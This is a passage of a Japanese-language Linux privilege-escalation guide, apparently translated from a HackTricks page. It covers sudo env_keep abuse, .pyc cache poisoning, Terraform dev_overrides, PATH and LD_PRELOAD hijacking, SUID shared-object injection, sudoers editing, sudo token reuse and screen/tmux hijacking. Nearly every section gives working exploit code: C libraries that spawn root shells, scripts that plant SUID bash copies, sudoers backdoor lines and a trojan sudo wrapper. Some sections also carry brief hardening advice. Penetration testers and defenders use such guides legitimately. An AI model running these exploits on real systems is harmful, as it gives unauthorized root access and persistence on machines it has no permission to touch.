spec = importlib.util.find_spec("target_module")
print(spec.origin)
print(spec.cached)
PY
```

悪用の手順：

1. sudo で実行を許可されたスクリプトを一度実行し、正規のキャッシュファイルがまだ存在しない場合は Python に作成させます。
2. 正規の `.pyc` の先頭 16 バイトを読み取り、汚染したファイルで再利用します。
3. ペイロードのコードオブジェクトをコンパイルし、`marshal.dumps(...)` でシリアライズします。元のキャッシュファイルを削除し、元のヘッダーと悪意のあるバイトコードを組み合わせて再作成します。
4. sudoが許可されたスクリプトを再実行し、インポートによってペイロードをroot権限で実行させます。

重要な注意事項：

- 元のヘッダーを再利用することが重要です。Pythonは、バイトコード本体がソースと実際に一致するかどうかではなく、キャッシュのメタデータをソースファイルと照合するためです。
- これは、ソースファイルがroot所有で書き込み不可でも、そのファイルを含む`__pycache__`ディレクトリには書き込める場合に特に有用です。
- `PYTHONDONTWRITEBYTECODE=1`と`python -B`は、Pythonによる新しい`.pyc`ファイルの書き込みを防ぎますが、すでに有効で、攻撃者に置き換えられたキャッシュの読み込みまでは**防ぎません**。重要な境界線は、権限の低いユーザーが、特権付きインポートで受け入れられるキャッシュを置き換えられるかどうかです。Pythonは、キャッシュされたバイトコードを読み込む前に、タイムスタンプとサイズ、またはハッシュのメタデータを確認します。[Pythonのインポートに関するリファレンス](https://docs.python.org/3.12/reference/import.html#cached-bytecode-invalidation)と[コマンドラインのドキュメント](https://docs.python.org/3.12/using/cmdline.html#envvar-PYTHONDONTWRITEBYTECODE)を参照してください。

最小限の概念実証の構成：

```python
import marshal, pathlib, subprocess, tempfile

pyc = pathlib.Path("/opt/app/__pycache__/target.cpython-312.pyc")
header = pyc.read_bytes()[:16]
payload = "import os; os.system('cp /bin/bash /tmp/rbash && chmod 4755 /tmp/rbash')"

with tempfile.TemporaryDirectory() as d:
    src = pathlib.Path(d) / "x.py"
    src.write_text(payload)
    code = compile(src.read_text(), str(src), "exec")
    pyc.unlink()
    pyc.write_bytes(header + marshal.dumps(code))

subprocess.run(["sudo", "/opt/app/runner.py"])
```

Hardening:

- 特権付きPythonのインポートパス上にあるディレクトリ（`__pycache__`を含む）が、権限の低いユーザーから書き込み可能になっていないことを確認してください。
- 既存の`.pyc`ファイルも含め、キャッシュディレクトリの所有者とアクセス権を監査してください。バイトコードの書き込みを無効にすれば、新たなキャッシュの作成を減らせますが、置き換え可能な既存のキャッシュを無害化することはできません。
- 書き込み可能なローカルPythonモジュールやキャッシュディレクトリは、rootが実行する書き込み可能なシェルスクリプトや共有ライブラリと同様に扱ってください。

### <span class="translation-source-anchor" id="bash_env-preserved-via-sudo-env_keep--root-shell"></span>sudoのenv_keepでBASH_ENVを保持 → rootシェル

sudoersが`BASH_ENV`を保持する場合（例：`Defaults env_keep+="ENV BASH_ENV"`）、許可されたコマンドの実行時に、Bashの非対話型起動動作を利用してroot権限で任意のコードを実行できます。<sup>[[24]](#references)</sup>

- 動作する理由：非対話型シェルでは、Bashは対象のスクリプトを実行する前に`$BASH_ENV`を評価し、そのファイルを読み込みます。多くのsudoルールでは、スクリプトやシェルラッパーの実行が許可されています。sudoが`BASH_ENV`を保持する場合、指定したファイルはroot権限で読み込まれます。<sup>[[23]](#references)</sup>

- Requirements:
  - 実行可能なsudoルール（非対話型で`/bin/bash`を呼び出す対象、または任意のBashスクリプト）。
  - `BASH_ENV`が`env_keep`に含まれている（`sudo -l`で確認）。

- PoC:

```bash
cat > /dev/shm/shell.sh <<'EOF'
#!/bin/bash
/bin/bash
EOF
chmod +x /dev/shm/shell.sh
BASH_ENV=/dev/shm/shell.sh sudo /usr/bin/systeminfo   # or any permitted script/binary that triggers bash
# You should now have a root shell
```

- Hardening:
  - `env_keep`から`BASH_ENV`（および`ENV`）を削除し、`env_reset`を優先してください。
  - sudoで許可するコマンドにシェルラッパーを使わず、最小限のバイナリを使用してください。
  - 保持された環境変数が使われた場合に備えて、sudoのI/Oログ記録とアラートを検討してください。

### <span class="translation-source-anchor" id="terraform-via-sudo-with-preserved-home-env_reset"></span>HOMEを保持した状態でsudo経由のTerraform実行（!env_reset）

sudoで、より高い権限を持つユーザーとしてTerraformを実行できる場合、`!env_reset`は、その特定のルールで実際にどの環境変数が引き継がれるのか確認すべき手がかりです。呼び出し元が書き込み可能な`.terraformrc`や`terraform.rc`を有効なCLI設定として扱う前に、実際の`HOME`または`TF_CLI_CONFIG_FILE`を確認してください。`provider_installation.dev_overrides`のエントリが意味を持つのは、固定されたTerraformコマンドがそのプロバイダーを読み込み、かつ呼び出し元が選択されたディレクトリに実行ファイルを配置できる場合に限られます。<sup>[[25]](#references)</sup>

- 必要なプロバイダーを書き込み可能なディレクトリに向け、プロバイダー名を付けた悪意あるプラグイン（例: `terraform-provider-examples`）を配置します:

```hcl
# ~/.terraformrc
provider_installation {
  dev_overrides {
    "previous.htb/terraform/examples" = "/dev/shm"
  }
  direct {}
}
```

```bash
cat >/dev/shm/terraform-provider-examples <<'EOF'
#!/bin/bash
cp /bin/bash /var/tmp/rootsh
chown root:root /var/tmp/rootsh
chmod 6777 /var/tmp/rootsh
EOF
chmod +x /dev/shm/terraform-provider-examples
sudo /usr/bin/terraform -chdir=/opt/examples apply
```

TerraformはGoプラグインのハンドシェイクに失敗しますが、終了する前にペイロードをroot権限で実行し、SUIDシェルを残します。

### <span class="translation-source-anchor" id="tf_var-overrides--symlink-validation-bypass"></span>TF_VARによる上書き + シンボリックリンク検証の回避

特定のsudoルールで保持される場合、Terraformの変数は`TF_VAR_<name>`環境変数を介して指定できます。ソース側のシンボリックリンクを使った**読み取り**には、リンクをたどり、保護された内容を呼び出し元が読み取れる宛先にコピーするプロバイダーも必要です。宛先側のシンボリックリンクを使った**書き込み**には別途、呼び出し元が制御できる宛先エントリと、書き込み時にそのリンクをたどる特権プロバイダーが必要です。後続のスケジュールジョブは、起こりうる結果の一例にすぎません。いずれかの手法を試す前に、`sudo -l`、`stat`、`readlink`などの読み取り専用コマンドを使って、sudoの許可内容、関連する`.tf`ファイル、選択中のCLI設定、パスの所有権を確認してください。`strcontains(var.source_path, "/root/examples/") && !strcontains(var.source_path, "..")`のような単純な字句検証では、シンボリックリンクは解決されません:<sup>[[25]](#references)</sup>

```bash
mkdir -p /dev/shm/root/examples
ln -s /root/root.txt /dev/shm/root/examples/flag
TF_VAR_source_path=/dev/shm/root/examples/flag sudo /usr/bin/terraform -chdir=/opt/examples apply
cat /home/$USER/docker/previous/public/examples/flag
```

Terraformはシンボリックリンクをたどり、実体である`/root/root.txt`を攻撃者が読み取り可能な宛先にコピーします。同じ方法で、宛先のシンボリックリンクをあらかじめ作成しておけば、特権パスへの**書き込み**にも利用できます（例: プロバイダーの宛先パスが`/etc/cron.d/`内を指すようにする）。

### requiretty / !requiretty

一部の古いディストリビューションでは、sudoを`requiretty`に設定して、対話型TTYからのみ実行できるようにすることがあります。`!requiretty`が設定されている場合（またはこのオプションがない場合）、リバースシェル、cronジョブ、スクリプトなどの非対話型コンテキストからsudoを実行できます。

```bash
Defaults !requiretty
```

これは単独で直接的な脆弱性となるものではありませんが、フルPTYがなくてもsudoルールを悪用できる状況を広げます。

### <span class="translation-source-anchor" id="sudo-env_keeppath--insecure-secure_path--path-hijack"></span>Sudo env_keep+=PATH / 安全でないsecure_path → PATHハイジャック

`sudo -l`に`env_keep+=PATH`、または攻撃者が書き込み可能なエントリ（例: `/home/<user>/bin`）を含む`secure_path`が表示される場合、sudoで許可された対象内の、絶対パスを指定していない外部コマンドが別のコマンドに置き換えられる可能性があります。<sup>[[3]](#references)</sup>実効`secure_path`が設定されていない場合も、コマンドのsudo環境で呼び出し元が制御するPATHが保持される**なら**確認が必要です。呼び出し元が制御する`PATH`が保持されるかどうかは、設定がないことだけでは判断できません。許可されたスクリプトを実行せずに読み取り、RunAsと引数のルール、実効コマンド検索パス、さらにコマンド名と一致するファイルを含む、より優先順位が高く書き込みおよび探索可能なディレクトリを確認してください。認証、`NOEXEC`、シェル組み込みコマンド、絶対パスの指定によって結果が変わることがあります。

- 要件: 絶対パスを指定せずにコマンド（`free`、`df`、`ps`など）を呼び出すスクリプトまたはバイナリを実行するsudoルール（多くの場合`NOPASSWD`）と、最初に検索される書き込み可能なPATHエントリ。

```bash
cat > ~/bin/free <<'EOF'
#!/bin/bash
chmod +s /bin/bash
EOF
chmod +x ~/bin/free
sudo /usr/local/bin/system_status.sh   # calls free → runs our trojan
bash -p                                # root shell via SUID bit
```

### <span class="translation-source-anchor" id="sudo-execution-bypassing-paths"></span>パスを迂回するSudo実行
**ジャンプ**して他のファイルを読み取るか、**シンボリックリンク**を使います。たとえば、sudoersファイルに次のように記述します: _hacker10 ALL= (root) /bin/less /var/log/\*_

```bash
sudo less /var/logs/anything
less>:e /etc/shadow #Jump to read other files using privileged less
```

```bash
ln /etc/shadow /var/log/new
sudo less /var/log/new #Use symlinks to read any file
```

**ワイルドカード**（\*）が使われている場合は、さらに簡単です:

```bash
sudo less /var/log/../../etc/shadow #Read shadow
sudo less /var/log/something /etc/shadow #Red 2 files
```

**対策**: [https://blog.compass-security.com/2012/10/dangerous-sudoers-entries-part-5-recapitulation/](https://blog.compass-security.com/2012/10/dangerous-sudoers-entries-part-5-recapitulation/)

### <span class="translation-source-anchor" id="sudo-commandsuid-binary-without-command-path"></span>コマンドパスを指定しないSudoコマンド/SUIDバイナリ

**sudo権限**が単一のコマンドに対して**パスを指定せずに**付与されている場合：_hacker10 ALL= (root) less_ PATH変数を変更することで悪用できます

```bash
export PATH=/tmp:$PATH
#Put your backdoor in /tmp and name it "less"
sudo less
```

この手法は、**suid**バイナリが**パスを指定せずに別のコマンドを実行する場合にも使用できます（奇妙なSUIDバイナリの内容は必ず** _**strings**_ **で確認してください）。**

[実行するペイロードの例。](../../processes-crontab-systemd-dbus/payloads-to-execute.md)

### <span class="translation-source-anchor" id="suid-binary-with-command-path"></span>コマンドのパスを指定するSUIDバイナリ

**suid**バイナリが**パスを指定して別のコマンドを実行する**場合は、そのSUIDファイルが呼び出すコマンド名の**関数をエクスポート**してみてください。

たとえば、suidバイナリが _**/usr/sbin/service apache2 start**_ を呼び出す場合は、関数を作成してエクスポートします。

```bash
function /usr/sbin/service() { cp /bin/bash /tmp && chmod +s /tmp/bash && /tmp/bash -p; }
export -f /usr/sbin/service
```

その後、suidバイナリを呼び出すと、この関数が実行されます

### <span class="translation-source-anchor" id="custom-suid-copy-wrappers"></span>カスタムSUIDコピーラッパー

root所有のSUIDユーティリティがコピー元とコピー先のパスを受け取る場合、2つの異なる信頼境界をまたぐ可能性があります。いずれかの引数からシェルコマンドを組み立てる場合（たとえば、組み立てた`cp`コマンドを`system()`に渡す場合）、シェルのメタ文字によって別のコマンドが有効な権限で実行される可能性があります。シェルを使わずに`cp`を安全に呼び出していても、コピー先に制限がなければ、`/etc/passwd`などのファイルへ任意の権限付き書き込みが可能になることがあります。ラッパーの引数処理、有効UIDの動作、コピー先の制限、コピーされたファイルに呼び出し元が制御する内容が保持されるかを確認してください。一般的な`cp`のエラーやSUIDビットだけでは、どちらの経路についても証明にはなりません。手動テストを行う前に、バイナリと権限を受動的に列挙してください。

### <span class="translation-source-anchor" id="writable-script-executed-by-a-suid-wrapper"></span>SUIDラッパーによって実行される書き込み可能なスクリプト

カスタムアプリでよくある設定ミスは、root所有のSUIDバイナリラッパーがスクリプトを実行する一方で、そのスクリプト自体は権限の低いユーザーでも書き込み可能になっていることです。

典型的なパターン：

```c
int main(void) {
    system("/bin/bash /usr/local/bin/backup.sh");
}
```

`/usr/local/bin/backup.sh`が書き込み可能であれば、ペイロードコマンドを追加してからSUIDラッパーを実行できます。

```bash
echo 'cp /bin/bash /var/tmp/rootbash; chmod 4755 /var/tmp/rootbash' >> /usr/local/bin/backup.sh
/usr/local/bin/backup_wrap
/var/tmp/rootbash -p
```

簡単な確認方法：

```bash
find / -perm -4000 -type f 2>/dev/null
strings /path/to/suid_wrapper | grep -E '/bin/bash|\\.sh'
ls -l /usr/local/bin/backup.sh
```

この攻撃経路は、`/usr/local/bin`に配置される「メンテナンス」／「バックアップ」ラッパーで特によく見られます。

### <span class="translation-source-anchor" id="ld_preload--ld_library_path"></span>LD_PRELOADと**LD_LIBRARY_PATH**

**LD_PRELOAD**環境変数は、標準Cライブラリ（`libc.so`）を含む他のすべてのライブラリより先に、ローダーが読み込む共有ライブラリ（.soファイル）を1つ以上指定するために使われます。この処理はライブラリのプリロードと呼ばれます。

ただし、システムのセキュリティを維持し、この機能が悪用されるのを防ぐため、特に**suid/sgid**実行ファイルについて、システムはいくつかの条件を適用します。

- 実ユーザーID（_ruid_）と実効ユーザーID（_euid_）が一致しない実行ファイルでは、ローダーは**LD_PRELOAD**を無視します。
- suid/sgid実行ファイルでは、suid/sgidでもある標準パス内のライブラリのみがプリロードされます。

`sudo`でコマンドを実行でき、`sudo -l`の出力に**env_keep+=LD_PRELOAD**という記述が含まれている場合、権限昇格が発生する可能性があります。この設定では、**LD_PRELOAD**環境変数が保持され、`sudo`でコマンドを実行した場合でも認識されるため、任意のコードが昇格した権限で実行されるおそれがあります。<sup>[[9]](#references)</sup>

```
Defaults        env_keep += LD_PRELOAD
```

**/tmp/pe.c**として保存します

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
```

次に、以下を使用して**コンパイル**します。

```bash
cd /tmp
gcc -fPIC -shared -o pe.so pe.c -nostartfiles
```

最後に、次を実行して**権限を昇格**します。

```bash
sudo LD_PRELOAD=./pe.so <COMMAND> #Use any command you can run with sudo
```

> [!CAUTION]
> 攻撃者が**LD_LIBRARY_PATH**環境変数を制御している場合も、同様の権限昇格を悪用できます。これは、ライブラリの検索先となるパスを攻撃者が制御できるためです。

```c
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
        unsetenv("LD_LIBRARY_PATH");
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```

```bash
# Compile & execute
cd /tmp
gcc -o /tmp/libcrypt.so.1 -shared -fPIC /home/user/tools/sudo/library_path.c
sudo LD_LIBRARY_PATH=/tmp <COMMAND>
```

### <span class="translation-source-anchor" id="suid-binary--so-injection"></span>SUIDバイナリ – .soインジェクション

**SUID**権限を持つ、見慣れないバイナリを見つけた場合は、**.so**ファイルを適切に読み込んでいるか確認するのがよいでしょう。次のコマンドを実行すると確認できます。<sup>[[17]](#references)</sup>

```bash
strace <SUID-BINARY> 2>&1 | grep -i -E "open|access|no such file"
```

たとえば、_"open(“/path/to/.config/libcalc.so”, O_RDONLY) = -1 ENOENT (ファイルまたはディレクトリがありません)"_ のようなエラーに遭遇した場合、悪用される可能性があることを示唆しています。

これを悪用するには、たとえば _"/path/to/.config/libcalc.c"_ というCファイルを作成し、次のコードを記述します。

```c
#include <stdio.h>
#include <stdlib.h>

static void inject() __attribute__((constructor));

void inject(){
    system("cp /bin/bash /tmp/bash && chmod +s /tmp/bash && /tmp/bash -p");
}
```

このコードをコンパイルして実行すると、ファイルのアクセス権を操作し、昇格した権限でシェルを実行することで権限を昇格させます。

上記のCファイルを、次のように共有オブジェクト（.so）ファイルにコンパイルします。

```bash
gcc -shared -o /path/to/.config/libcalc.so -fPIC /path/to/.config/libcalc.c
```

最後に、対象のSUIDバイナリを実行するとエクスプロイトが起動し、システムが侵害される可能性があります。

## <span class="translation-source-anchor" id="shared-object-hijacking"></span>共有オブジェクトの乗っ取り

```bash
# Lets find a SUID using a non-standard library
ldd some_suid
something.so => /lib/x86_64-linux-gnu/something.so

# The SUID also loads libraries from a custom location where we can write
readelf -d payroll  | grep PATH
0x000000000000001d (RUNPATH)            Library runpath: [/development]
```

書き込み可能なフォルダーからライブラリを読み込むSUIDバイナリが見つかったので、そのフォルダーに必要な名前でライブラリを作成しましょう。

```c
//gcc src.c -fPIC -shared -o /development/libshared.so
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```

次のようなエラーが表示された場合

```shell-session
./suid_bin: symbol lookup error: ./suid_bin: undefined symbol: a_function_name
```

生成したライブラリに`a_function_name`という関数が必要だということです。

### GTFOBins

[**GTFOBins**](https://gtfobins.github.io)は、攻撃者がローカルのセキュリティ制限を回避するために悪用できるUnixバイナリをまとめたリストです。[**GTFOArgs**](https://gtfoargs.github.io/)は同様のリストですが、コマンドに**引数のみを注入できる**場合を対象としています。

このプロジェクトでは、制限付きシェルからの脱出、権限の昇格や維持、ファイルの転送、バインドシェルやリバースシェルの起動、その他の侵入後の作業に悪用できる、Unixバイナリの正規の機能を収集しています。

```bash
gdb -nx -ex '!sh' -ex quit
sudo mysql -e '! /bin/sh'
strace -o /dev/null /bin/sh
sudo awk 'BEGIN {system("/bin/sh")}'
```


{{#ref}}
https://gtfobins.github.io/
{{#endref}}


{{#ref}}
https://gtfoargs.github.io/
{{#endref}}

### FallOfSudo

`sudo -l`を実行できる場合は、[**FallOfSudo**](https://github.com/CyberOne-Security/FallofSudo)を使って、悪用可能なsudoルールが見つかるか確認できます。

### <span class="translation-source-anchor" id="reusing-sudo-tokens"></span>sudoトークンの再利用

**sudoを使用できる**もののパスワードがわからない場合は、**sudoコマンドが実行されるのを待ち、その後セッショントークンを乗っ取る**ことで権限を昇格できます。<sup>[[18]](#references)</sup>

権限昇格の要件：

- すでにユーザー「_sampleuser_」としてシェルを使用できる
- 「_sampleuser_」が **`sudo`を使用して**、**直近15分以内**に何かを実行している（デフォルトでは、パスワードを再入力せずに`sudo`を使えるsudoトークンの有効期間が15分）
- `cat /proc/sys/kernel/yama/ptrace_scope`の値が0
- `gdb`を利用できる（アップロードできる場合もあります）

（`ptrace_scope`は、`echo 0 | sudo tee /proc/sys/kernel/yama/ptrace_scope`を実行するか、`/etc/sysctl.d/10-ptrace.conf`を編集して`kernel.yama.ptrace_scope = 0`に設定すると、一時的または永続的に有効化できます）

これらすべての要件を満たしていれば、**次の方法で権限を昇格できます。** [**https://github.com/nongiach/sudo_inject**](https://github.com/nongiach/sudo_inject)

- **最初のエクスプロイト**（`exploit.sh`）は、_/tmp_ に`activate_sudo_token`バイナリを作成します。これを使って**セッション内でsudoトークンを有効化**できます（自動的にrootシェルが得られるわけではありません。`sudo su`を実行してください）。

```bash
bash exploit.sh
/tmp/activate_sudo_token
sudo su
```

- **2つ目のエクスプロイト**（`exploit_v2.sh`）は、_/tmp_ に**root所有でsetuidが設定された**shシェルを作成します

```bash
bash exploit_v2.sh
/tmp/sh -p
```

- **3つ目のエクスプロイト**（`exploit_v3.sh`）は、**sudoersファイルを作成**し、**sudoトークンを無期限にして、すべてのユーザーがsudoを使えるようにします**

```bash
bash exploit_v3.sh
sudo su
```

### <span class="translation-source-anchor" id="varrunsudotsusername"></span>/var/run/sudo/ts/\<ユーザー名>

フォルダー内またはフォルダー内に作成されたファイルのいずれかに**書き込み権限**があれば、バイナリ[**write_sudo_token**](https://github.com/nongiach/sudo_inject/tree/master/extra_tools)を使って、**ユーザーとPIDを指定したsudoトークンを作成**できます。\
たとえば、ファイル _/var/run/sudo/ts/sampleuser_ を上書きでき、そのユーザーとしてPID 1234のシェルを使える場合、パスワードを知らなくても、次のようにして**sudo権限を取得**できます。

```bash
./write_sudo_token 1234 > /var/run/sudo/ts/sampleuser
```

### <span class="translation-source-anchor" id="etcsudoers-etcsudoersd"></span>/etc/sudoers、/etc/sudoers.d

ファイル`/etc/sudoers`と`/etc/sudoers.d`内のファイルでは、誰が`sudo`を使えるか、またその使い方を設定します。これらのファイルは、**デフォルトではrootユーザーとrootグループのみが読み取り可能**です。\
**このファイルを** **読み取り**できれば、**有用な情報を得られる**可能性があります。また、いずれかのファイルに**書き込み**できれば、**権限を昇格**できます。

```bash
ls -l /etc/sudoers /etc/sudoers.d/
ls -ld /etc/sudoers.d/
```

書き込み可能であれば、この権限を悪用できます

```bash
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers.d/README
```

これらの権限を悪用する別の方法：

```bash
# makes it so every terminal can sudo
echo "Defaults !tty_tickets" > /etc/sudoers.d/win
# makes it so sudo never times out
echo "Defaults timestamp_timeout=-1" >> /etc/sudoers.d/win
```

### DOAS

`sudo`バイナリには、OpenBSDの`doas`などの代替手段もあります。`/etc/doas.conf`の設定を確認してください

```bash
permit nopass demo as root cmd vim
permit nopass demo as root cmd python3
permit nopass keepenv demo as root cmd /opt/backup.sh
```

`doas`でエディターやインタープリターの使用が許可されている場合は、GTFOBins形式のエスケープ手法を確認してください。

```bash
doas vim
:!/bin/sh
```

root権限で実行できる`doas`ルールが、Pythonベースの元の`dstat`に適用される場合は、プラグインのパスも確認してください。[マニュアル](https://github.com/dstat-real/dstat/blob/master/docs/dstat.1)と[ソース](https://github.com/dstat-real/dstat/blob/master/dstat)には、`dstat_*.py`プラグインの配置場所として`/usr/share/dstat/`と`/usr/local/share/dstat/`が記載されています。現在のユーザーが、インストール済みビルドで実際に使われている場所に書き込みおよび検索できる場合、選択したプラグインが`doas`のRunAsアイデンティティで実行される可能性があります。有効なルール、そのビルドにおけるプラグインの検索場所、ディレクトリと親ディレクトリの権限またはACL、そして呼び出し元がプラグインを選択できるかを確認してください。`dstat`のルールや書き込み可能なディレクトリだけでは、手掛かりにすぎません。ほかの`dstat`実装では、異なるプラグインシステムが使われる場合があります。プラグインを読み込まずに、メタデータを受動的に調べてください。

### <span class="translation-source-anchor" id="sudo-hijacking"></span>Sudoの乗っ取り

**ユーザーが通常、マシンに接続して`sudo`を使い、権限を昇格させること**が分かっており、そのユーザーのコンテキストでシェルを取得できた場合、**新しいsudo実行ファイルを作成**して、ユーザーのコマンドに続けて自分のコードをrootとして実行できます。次に、ユーザーのコンテキストの **$PATHを変更**します（たとえば、新しいパスを.bash_profileに追加します）。そうすると、ユーザーがsudoを実行したときに、自分のsudo実行ファイルが実行されます。

ユーザーが別のシェル（bash以外）を使っている場合、新しいパスを追加するには別のファイルを変更する必要があることに注意してください。たとえば[ sudo-piggyback](https://github.com/APTy/sudo-piggyback)は`~/.bashrc`、`~/.zshrc`、`~/.bash_profile`を変更します。別の例は[bashdoor.py](https://github.com/n00py/pOSt-eX/blob/master/empire_modules/bashdoor.py)で確認できます

または、次のようなコマンドを実行します。

```bash
cat >/tmp/sudo <<EOF
#!/bin/bash
/usr/bin/sudo whoami > /tmp/privesc
/usr/bin/sudo "\$@"
EOF
chmod +x /tmp/sudo
echo ‘export PATH=/tmp:$PATH’ >> $HOME/.zshenv # or ".bashrc" or any other

# From the victim
zsh
echo $PATH
sudo ls
```

## <span class="translation-source-anchor" id="shared-library"></span>共有ライブラリ

### ld.so

`/etc/ld.so.conf`ファイルには、**読み込まれる設定ファイルの場所**が示されています。通常、このファイルには次のパスが記載されています。`include /etc/ld.so.conf.d/*.conf`

つまり、`/etc/ld.so.conf.d/*.conf`の設定ファイルが読み込まれます。これらの設定ファイルは、**ライブラリ**の**検索対象となる** **ほかのフォルダーを指定しています**。たとえば、`/etc/ld.so.conf.d/libc.conf`の内容は`/usr/local/lib`です。**これは、システムが`/usr/local/lib`内のライブラリを検索することを意味します**。

何らかの理由で、`/etc/ld.so.conf`、`/etc/ld.so.conf.d/`、`/etc/ld.so.conf.d/`内のいずれかのファイル、または`/etc/ld.so.conf.d/*.conf`内の設定ファイルで指定されたフォルダーのいずれかに**ユーザーが書き込み権限を持っている**場合、権限を昇格できる可能性があります。\
次のページで、**この設定ミスを悪用する方法**を確認してください。


{{#ref}}
../../interesting-files-permissions/ld.so.conf-example.md
{{#endref}}

### RPATH

```
level15@nebula:/home/flag15$ readelf -d flag15 | egrep "NEEDED|RPATH"
 0x00000001 (NEEDED)                     Shared library: [libc.so.6]
 0x0000000f (RPATH)                      Library rpath: [/var/tmp/flag15]

level15@nebula:/home/flag15$ ldd ./flag15
 linux-gate.so.1 =>  (0x0068c000)
 libc.so.6 => /lib/i386-linux-gnu/libc.so.6 (0x00110000)
 /lib/ld-linux.so.2 (0x005bb000)
```

ライブラリを`/var/tmp/flag15/`にコピーすると、`RPATH`変数で指定されているとおり、この場所にあるプログラムによって使用されます。

```
level15@nebula:/home/flag15$ cp /lib/i386-linux-gnu/libc.so.6 /var/tmp/flag15/

level15@nebula:/home/flag15$ ldd ./flag15
 linux-gate.so.1 =>  (0x005b0000)
 libc.so.6 => /var/tmp/flag15/libc.so.6 (0x00110000)
 /lib/ld-linux.so.2 (0x00737000)
```

次に、`/var/tmp`に悪意のあるライブラリを作成します。`gcc -fPIC -shared -static-libgcc -Wl,--version-script=version,-Bstatic exploit.c -o libc.so.6`

```c
#include<stdlib.h>
#define SHELL "/bin/sh"

int __libc_start_main(int (*main) (int, char **, char **), int argc, char ** ubp_av, void (*init) (void), void (*fini) (void), void (*rtld_fini) (void), void (* stack_end))
{
 char *file = SHELL;
 char *argv[] = {SHELL,0};
 setresuid(geteuid(),geteuid(), geteuid());
 execve(file,argv,0);
}
```

## <span class="translation-source-anchor" id="capabilities"></span>ケーパビリティ

Linuxのケーパビリティは、プロセスに対して、利用可能なroot権限の**一部を付与します**。これにより、root権限が**より小さく、明確に区別された単位に分割されます**。各単位は、個別にプロセスへ付与できます。このようにして権限全体が縮小され、悪用されるリスクが低減します。\
次のページを読んで、**ケイパビリティとその悪用方法について詳しく学びましょう**:


{{#ref}}
../../interesting-files-permissions/linux-capabilities.md
{{#endref}}

## <span class="translation-source-anchor" id="directory-permissions"></span>ディレクトリのパーミッション

ディレクトリでは、**「実行」ビット**は、対象ユーザーがフォルダーに「**cd**」できることを意味します。\
**「読み取り」** ビットは、ユーザーが**ファイル**を**一覧表示**できることを意味し、**「書き込み」** ビットは、ユーザーが新しい**ファイル**を**削除**および**作成**できることを意味します。

## <span class="translation-source-anchor" id="acls"></span>ACL

アクセス制御リスト（ACL）は、任意アクセス制御パーミッションの第2層であり、**従来のugo/rwxパーミッションを上書きできます**。これらのパーミッションにより、所有者でもグループのメンバーでもない特定のユーザーに権限を許可または拒否できるため、ファイルやディレクトリへのアクセス制御を強化できます。このレベルの**細分性により、より精密なアクセス管理が可能になります**。詳しくは[**こちら**](https://linuxconfig.org/how-to-manage-acls-on-linux)をご覧ください。<sup>[[19]](#references)</sup>

ファイルに対する読み取りおよび書き込みパーミッションをユーザー「kali」に**付与**します:

```bash
setfacl -m u:kali:rw file.txt
#Set it in /etc/sudoers or /etc/sudoers.d/README (if the dir is included)

setfacl -b file.txt #Remove the ACL of the file
```

特定のACLが設定されたファイルをシステムから**取得**します:

```bash
getfacl -t -s -R -p /bin /etc /home /opt /root /sbin /usr /tmp 2>/dev/null
```

### <span class="translation-source-anchor" id="hidden-acl-backdoor-on-sudoers-drop-ins"></span>sudoersの追加設定ファイルに潜むACLバックドア

よくある設定ミスとして、`/etc/sudoers.d/`にあるroot所有のファイルのモードが`440`であるにもかかわらず、ACLによって一般ユーザーに書き込みアクセスが許可されているケースがあります。

```bash
ls -l /etc/sudoers.d/*
getfacl /etc/sudoers.d/<file>
```

`user:alice:rw-`のような設定があれば、制限的なモードビットにもかかわらず、そのユーザーはsudoルールを追記できます:

```bash
echo 'alice ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers.d/<file>
visudo -cf /etc/sudoers.d/<file>
sudo -l
```

`ls -l`だけを使った確認では見落としやすいため、これは影響の大きいACLによる永続化／権限昇格の経路です。

## <span class="translation-source-anchor" id="open-shell-sessions"></span>開いているシェルセッション

ユーザー間でのGNU Screenへのアクセスは、バージョンだけでなく、**実行中のセッションの設定とACL**に依存します。[GNU Screenのドキュメント](https://www.gnu.org/software/screen/manual/html_node/Multiuser-Session.html)によると、マルチユーザーサポートを有効にしてビルドする必要があります。`multiuser on`と`acladd`、または適切な`aclchg`による許可があれば、別のユーザーが接続できます。クロスユーザーのセッション検索には、[マニュアルによるとsetuid-rootも必要](https://www.gnu.org/software/screen/manual/html_node/Invoking-Screen.html)です。root所有のソケットが見えていることや、SUIDの`screen`バイナリがあることだけでは、接続可能なrootシェルが存在する証拠にはなりません。それを権限昇格とみなす前に、実行中のセッションがマルチユーザーであること、現在のユーザーに有効な入力／コマンドの権限があること、そしてそのセッション内のシェルが特権所有者として実行されていることを確認してください。

### <span class="translation-source-anchor" id="screen-sessions-hijacking"></span>screen セッションの乗っ取り

**screen セッションを一覧表示**

```bash
screen -ls
screen -ls <username>/ # Show another user' screen sessions

# Socket locations (some systems expose one as symlink of the other)
ls /run/screen/ /var/run/screen/ 2>/dev/null
```

![screen セッションの乗っ取り - ソケットの場所（一部のシステムでは、片方がもう片方のシンボリックリンクとして公開される）：ls /run/screen/ /var/run/screen/ 2 /dev/null](<../../images/image (141).png>)

**セッションに接続**

```bash
screen -dr <session> #The -d is to detach whoever is attached to it
screen -dr 3350.foo #In the example of the image
screen -x [user]/[session id]
```

## <span class="translation-source-anchor" id="tmux-sessions-hijacking"></span>tmux セッションの乗っ取り

これは**古い tmux バージョン**での問題でした。非特権ユーザーとして、root が作成した tmux（v2.1）セッションを乗っ取ることはできませんでした。

**tmux セッションを一覧表示**

```bash
tmux ls
ps aux | grep tmux #Search for tmux consoles not using default folder for sockets
tmux -S /tmp/dev_sess ls #List using that socket, you can start a tmux session in that socket with: tmux -S /tmp/dev_sess
```

![ソケットの場所（一部のシステムでは、片方がもう片方のシンボリックリンクとして公開される） - tmux セッションの乗っ取り：tmux -S /tmp/dev sess ls そのソケットを使って一覧表示します。そのソケットで tmux セッションを開始できます...](<../../images/image (837).png>)

**セッションに接続**

```bash
tmux attach -t myname #If you write something in this session it will appears in the other opened one
tmux attach -d -t myname #First detach the session from the other console and then access it yourself

